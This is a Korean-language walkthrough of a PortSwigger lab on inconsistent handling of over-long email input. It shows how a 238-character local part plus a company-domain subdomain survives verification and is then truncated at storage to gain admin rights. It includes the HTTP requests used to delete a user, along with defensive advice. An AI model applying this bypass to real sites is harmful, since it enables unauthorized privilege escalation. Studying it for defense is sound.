# Lab: Inconsistent handling of exceptional input

## 개요

- **난이도**: Practitioner
- **주제**: Business Logic — 비정상 입력 처리 불일치 / 이메일 길이 절단 / 권한 판별 우회
- **링크**: https://portswigger.net/web-security/logic-flaws/examples/lab-logic-flaws-inconsistent-handling-of-exceptional-input

## 목표

회원가입 시 이메일 처리의 불일치를 이용해 **DontWannaCry 직원 권한을 얻고**,
관리자 패널에서 `carlos` 계정을 삭제한다.

- 힌트: 등록 페이지에 "DontWannaCry 직원은 `@dontwannacry.com` 이메일을 사용하라"는 안내가 있다.
- 관리자 패널 경로: `/admin`
- 랩 배너의 **Email client** 링크로 자신의 이메일 서버에 접근할 수 있다.

## 배경 개념 — 입력 처리 불일치(Exceptional Input)

```
[핵심 아이디어]
  같은 이메일 주소를 두 가지 방식으로 처리한다.
    1) 검증/메일 발송 단계: 입력된 전체 주소를 사용
    2) 계정 저장 단계       : 255자에서 잘라서 저장
  → "검증한 값"과 "저장된 값"이 달라진다.

[이 랩의 구조]
  관리자 접근 조건: 저장된 이메일이 @dontwannacry.com 으로 끝나는가
  회원가입 시 이메일은 255자로 절단되어 저장된다.

  공격자는 이메일을 아주 길게 만들고,
  255번째 문자까지가 "@dontwannacry.com" 으로 끝나도록 구성한다.
  → 메일은 긴 전체 주소(서브도메인)로 정상 발송되어 소유 확인이 가능하고,
    저장된 값은 잘려서 @dontwannacry.com 으로 끝나 권한 검사를 통과한다.
```

```
[왜 메일이 도착하는가]
  이메일 서버는 자신의 도메인과 "모든 서브도메인"으로 온 메일을 수신한다.
  예) @EMAIL-ID.exploit-server.net
      dontwannacry.com.EMAIL-ID.exploit-server.net  ← 서브도메인이므로 수신 가능
  → 전체 주소는 유효하게 메일을 받을 수 있지만,
    저장 시 255자로 잘리면서 회사 도메인처럼 보이게 된다.
```

## 취약 지점

```
[근본 원인]
  1) 이메일 입력을 길이 초과 시 "거부"하지 않고 "절단"해서 저장한다.
  2) 회원가입 검증/메일 발송은 절단 전 전체 주소를 사용한다.
  3) 계정 저장 및 권한 판별은 절단 후 주소를 사용한다.
  4) 관리자 권한을 사용자가 제어 가능한 이메일 도메인으로 판별한다.
  5) 절단 후 주소에 대한 소유 확인(재검증)이 없다.
```

## 공격 단계

### 1단계 — 관리자 경로 및 권한 조건 확인

`/admin` 에 접근하면 거부되지만, 메시지에서 **DontWannaCry 사용자만 접근 가능**함을 알 수 있다.

```
GET /admin HTTP/1.1
Host: <lab-host>
```

```
[추정]
  관리자 판별 기준 = 이메일 도메인 @dontwannacry.com
```

### 2단계 — 이메일 서버 도메인 확인

랩 배너의 **Email client** 링크를 열어 자신의 이메일 주소/도메인을 확인한다.

```
예) attacker@<EMAIL-ID>.exploit-server.net
    → 수신 도메인: <EMAIL-ID>.exploit-server.net
    → 이 도메인과 모든 서브도메인으로 온 메일을 볼 수 있다.
```

### 3단계 — 255번째가 "@dontwannacry.com" 으로 끝나도록 이메일 구성

`@dontwannacry.com` 의 길이는 17자다.

```
255 - 17 = 238
→ 로컬 파트를 238자로 만들면, 255자 절단 시 정확히 @dontwannacry.com 으로 끝난다.
```

구성할 이메일:

```
"a" × 238 + "@dontwannacry.com." + <EMAIL-ID>.exploit-server.net
```

```
[예]
  aaaa...aaaa@dontwannacry.com.<EMAIL-ID>.exploit-server.net
  └─ 238자 ─┘└──── 18자 ────┘└──── 이메일 서버 도메인 ────┘

  전체 주소는 255자를 훨씬 넘지만,
  메일 서버 입장에서는 dontwannacry.com.<EMAIL-ID>.exploit-server.net
  서브도메인으로 배달되므로 확인 메일을 받을 수 있다.
```

### 4단계 — 회원가입 및 이메일 확인

`/register` 에서 위 이메일로 계정을 등록한다.

```http
POST /register HTTP/1.1
Host: <lab-host>
Content-Type: application/x-www-form-urlencoded

csrf=<token>&username=<username>&email=<long-email>&password=<password>
```

```
[결과]
  "Please check your emails for your account registration link"
  → 이메일 클라이언트에 확인 메일 도착
```

메일의 확인 링크를 열어 등록을 완료한다.

```
GET /register?temp-registration-token=<token> HTTP/1.1
Host: <lab-host>
```

```
→ "Account registration successful!"
```

### 5단계 — 로그인 후 절단된 이메일 확인

로그인하고 **My account** 페이지에서 저장된 이메일을 확인한다.

```
Your email is: aaaa...aaaa@dontwannacry.com
```

```
[핵심]
  실제 가입에 사용한 전체 주소는 @dontwannacry.com.<EMAIL-ID>... 였지만,
  DB에는 255자로 잘려 @dontwannacry.com 으로 끝나는 값이 저장됐다.
  → 관리자 권한 판별을 통과한다.
```

### 6단계 — 관리자 패널에서 carlos 삭제

`/admin` 에 접근해 `carlos` 삭제 링크를 호출한다.

```http
GET /admin/delete?username=carlos HTTP/1.1
Host: <lab-host>
Cookie: session=<session>
```

```
[정리]
  /admin 권한 조건 확인
    → 이메일 서버 도메인 확인
    → 238자 로컬파트 + @dontwannacry.com + 서브도메인으로 가입
    → 확인 메일 수신/클릭 (전체 주소로 배달)
    → 저장 시 255자 절단 → @dontwannacry.com 으로 끝남
    → 관리자 패널 접근 → carlos 삭제 → 랩 해결
```

## 검증 포인트

```
[1] 길이 경계 테스트
  - 254, 255, 256자 이메일을 각각 가입시켜 저장/표시/권한 판정 차이를 비교.
  - "거부"인지 "절단"인지 확인.

[2] 검증 시점 vs 저장 시점 비교
  - 회원가입 검증, 메일 발송, DB 저장, 로그인 후 표시, 권한 판별이
    각각 어떤 값을 사용하는지 추적.

[3] 서브도메인 메일 수신 확인
  - 메일 서버가 서브도메인까지 수신하는지 확인.
  - 확인 메일이 실제로 도착하는지 검증.

[4] 권한 판별 속성 확인
  - 이메일 도메인처럼 사용자가 바꿀 수 있는 값으로 권한을 판단하는지 확인.
```

## 방어

```
[근본 원칙]
  입력은 "일관되게" 검증하고, 검증한 값과 저장/권한 판정에 쓰는 값을 동일하게 유지한다.
  길이 초과 입력은 절단하지 말고 거부한다.

[구체적 방어]
  1. 길이 초과 시 거부
     - 이메일 최대 길이를 명시하고, 초과하면 가입 자체를 거부.
     - 절단(truncate) 후 저장하는 방식은 검증-저장 불일치를 만든다.

  2. 단일 정규화 파이프라인
     - 검증·저장·메일 발송·권한 판정에 동일한 정규화/길이 검사를 적용.
     - 저장 전 최종 값을 기준으로 소유 확인을 수행.

  3. 권한을 이메일 도메인에 의존하지 않기
     - 관리자/직원 권한은 서버 측 role 테이블로 관리.
     - 이메일 도메인은 보조 신호로만 사용하고, 소유 확인된 값만 신뢰.

  4. 정확한 도메인 검증
     - 단순 suffix 비교가 아니라 정규화된 도메인을 정확히 비교.
     - 서브도메인/유사 도메인(dontwannacry.com.evil.com)을 허용하지 않도록 검증.

  5. 경계값 테스트
     - 254/255/256자, 다국어/유니코드, 서브도메인 이메일 등으로 회귀 테스트.
     - 저장된 값과 권한 판정 결과가 일치하는지 자동 검증.
```

## 핵심 정리

- 회원가입 검증/메일 발송은 **전체 이메일 주소**를 사용했지만, 계정 저장 시 **255자로 절단**했다.
- 로컬 파트를 238자로 만들어 `@dontwannacry.com` 이 정확히 255번째에서 끝나도록 하면,
  메일은 서브도메인으로 정상 수신되고 저장된 이메일은 `@dontwannacry.com` 으로 끝나 관리자 권한을 얻는다.
- 본질은 **검증 시점과 저장 시점의 입력 처리 불일치**이며, 권한을 사용자 제어 속성(이메일)으로 판별한 것이다.
- 방어는 **길이 초과 입력 거부 + 검증·저장·권한 판정의 일관성 + 서버 측 역할 기반 권한**이다.

## 배운 점

- 같은 입력이라도 "검증할 때"와 "저장할 때" 다르게 처리되면 보안 경계가 무너진다.
- 길이 제한은 자르는(truncate) 것이 아니라 거부(reject)해야 한다.
- 이메일 서브도메인 수신 특성과 255자 절단이 결합하면 도메인 기반 권한 검사가 우회될 수 있다.
- 권한은 이메일처럼 사용자가 통제 가능한 속성이 아니라, 서버가 관리하는 역할 정보로 판단해야 한다.
